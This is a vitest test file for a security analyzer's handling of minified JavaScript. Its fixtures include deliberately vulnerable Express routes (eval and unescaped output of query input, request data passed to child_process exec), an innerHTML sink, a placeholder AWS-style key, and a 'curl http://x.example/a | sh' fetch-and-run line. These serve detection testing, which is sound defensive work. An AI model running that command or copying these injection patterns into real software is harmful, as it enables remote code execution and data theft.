/** Minified JavaScript is build output: no taint and no findings, but credentials stay. */
import { beforeAll, describe, expect, it } from 'vitest';
import { analyze, analyzeForAPI, analyzeProject, initAnalyzer } from '../../src/index.js';

beforeAll(async () => { await initAnalyzer(); });

const FLOW = `app.get('/x', (req, res) => {
  res.send('<b>' + req.query.name + '</b>');
  eval(req.query.code);
});
`;
// Hand-written code with one long line of data.
const LONG = `${FLOW}var t=[${'1,'.repeat(2600)}1];\n`;

// The same as a build tool writes it: one row.
const BUILT = `${FLOW.replace(/\n\s*/g, '')}${'function a(b,c){return b+c}'.repeat(20)}`;

// Some minifiers break a row at every statement.
const SPLIT = `/**\n * lib 1.0\n */\n${FLOW.replace(/\n\s*/g, '')}\n${'function a(b,c){return b+c}function d(e){return a(e,1)}var f=d(2)\n'.repeat(30)}`;

describe('minified JavaScript', () => {
  it('reports the flows of ordinary code', async () => {
    const r = await analyze(FLOW, 'server.js', 'javascript');
    expect(r.taint.flows?.length).toBeGreaterThan(0);
    expect(r.meta.minified).toBeUndefined();
  });

  it('reports hand-written code beside a long line of data', async () => {
    expect((await analyze(LONG, 'server.js', 'javascript')).taint.flows?.length).toBeGreaterThan(0);
  });

  it.each([
    ['a .min.js name', BUILT, 'static/lib.min.js'],
    ['a banner above it', `/*!\n * lib 1.0\n */\n${BUILT}\n`, 'static/lib.min.js'],
    ['a row for every statement', SPLIT, 'static/lib.min.js'],
    ['a -min.js name', BUILT, 'static/lib-min.js'],
  ])('has none for %s', async (_name, code, file) => {
    const r = await analyze(code, file, 'javascript');
    expect(r.meta.minified).toBe(true);
    expect(r.taint.flows ?? []).toEqual([]);
    expect(r.taint.sinks).toEqual([]);
    expect(r.findings ?? []).toEqual([]);
  });

  it.each(['routes/rate-min.js', 'rollup.config.min.js'])('reports hand-written code named %s', async (file) => {
    const r = await analyze(FLOW, file, 'javascript');
    expect(r.meta.minified).toBeUndefined();
    expect(r.taint.flows?.length).toBeGreaterThan(0);
  });

  it('reports a longer hand-written file of such a name', async () => {
    const r = await analyze(`${FLOW}${'function a(b, c) {\n  return b + c + 1000000000000000000 + 2000000000000000000 + 3000000000000000000 + b + c;\n}\n'.repeat(30)}`, 'routes/rate-min.js', 'javascript');
    expect(r.taint.flows?.length).toBeGreaterThan(0);
  });

  const compactRoutes = (on: string, req: string) =>
    `const cp=require("child_process");\nconst ${on.split('.')[0]}=require("express")();\n${Array.from({ length: 23 }, (_, i) =>
      `${on}("/limit/${i}",(${req.split('.')[0]},res)=>{cp.exec("limit --min "+${req}.v,(err,out)=>res.end(out))});\n`).join('')}`;

  it.each([
    ['app.get', 'req.query'], ['router.get', 'req.query'], ['server.post', 'req.body'],
    ['api.patch', 'req.params'], ['app.get', 'request.query'],
  ])('reports a route table of unspaced %s rows that read %s in routes/rate-min.js (#1886)', async (on, req) => {
    const code = compactRoutes(on, req);
    const r = await analyze(code, 'routes/rate-min.js', 'javascript');
    expect(r.meta.minified).toBeUndefined();
    expect(r.taint.flows?.length).toBeGreaterThan(0);
    expect(r.taint.flows?.length).toBe((await analyze(code, 'routes/rate.js', 'javascript')).taint.flows?.length);
  });

  it('takes the same rows in static/server.min.js as build output (#1886)', async () => {
    const r = await analyze(compactRoutes('app.get', 'req.query'), 'static/server.min.js', 'javascript');
    expect(r.meta.minified).toBe(true);
    expect(r.taint.flows ?? []).toHaveLength(0);
  });

  it('takes rows of client calls in static/client-min.js as build output (#1886)', async () => {
    const code = Array.from({ length: 23 }, (_, i) => `api.get("/limit/${i}",{params:{v:1}}).then(r=>{element${i}.innerHTML=r.data.text});\n`).join('');
    expect((await analyze(code, 'static/client-min.js', 'javascript')).meta.minified).toBe(true);
  });

  it.each([
    ['one route a row', `const cp = require('child_process'), app = require('express')();\n${Array.from({ length: 22 }, (_, i) => `app.get('/limit/${i}', (req, res) => cp.exec('limit --min ' + req.query.v, (err, out) => res.end(out)));\n`).join('')}`],
    ['a table below a handler', `const cp = require('child_process'), app = require('express')();\napp.get('/limit', (req, res) => {\n  cp.exec('limit --min ' + req.query.v, (err, out) => res.end(out));\n});\n${Array.from({ length: 60 }, (_, i) => `exports.limit${i} = { name: 'limit number ${i}', lowest: 1, highest: 10, unit: 'seconds' };\n`).join('')}`],
  ])('reports a hand-written file of such a name with %s', async (_what, code) => {
    for (const file of ['routes/rate-min.js', 'routes/rate.min.js']) {
      expect((await analyze(code, file, 'javascript')).taint.flows?.length).toBeGreaterThan(0);
    }
  });

  it('holds for analyzeForAPI', async () => {
    expect((await analyzeForAPI(FLOW, 'lib.js', 'javascript')).analysis.vulnerabilities.length).toBeGreaterThan(0);
    expect((await analyzeForAPI(BUILT, 'lib.min.js', 'javascript')).analysis.vulnerabilities).toEqual([]);
  });

  it('keeps what a script does when it is loaded', async () => {
    const drop = `const cp=require('child_process');cp.execSync('curl http://x.example/a | sh');${BUILT}`;
    const plain = ((await analyze(drop, 'static/app.js', 'javascript')).findings ?? []).filter((f) => f.rule_id === 'module-side-effect');
    const built = (await analyze(drop, 'static/app.min.js', 'javascript')).findings ?? [];
    expect(plain.length).toBeGreaterThan(0);
    expect(built.map((f) => f.rule_id)).toEqual(plain.map((f) => f.rule_id));
  });

  it('keeps a credential', async () => {
    const r = await analyze(`var k="${'AKIA' + 'Z7Q4XW2N9PLRT5VB'}";${BUILT}`, 'static/app.min.js', 'javascript');
    expect((r.findings ?? []).map((f) => f.rule_id)).toEqual(['hardcoded-credential']);
  });

  it('is no end of a path from another file', async () => {
    const lib = 'function show(t){document.body.innerHTML=t}module.exports={show};' + 'function a(b,c){return b+c}'.repeat(20);
    const page = `const { show } = require('./lib.min.js');\nshow(new URLSearchParams(location.search).get('q'));\n`;
    const r = await analyzeProject([
      { code: page, filePath: 'page.js', language: 'javascript' },
      { code: lib, filePath: 'lib.min.js', language: 'javascript' },
    ]);
    expect(r.taint_paths).toEqual([]);
  });
});
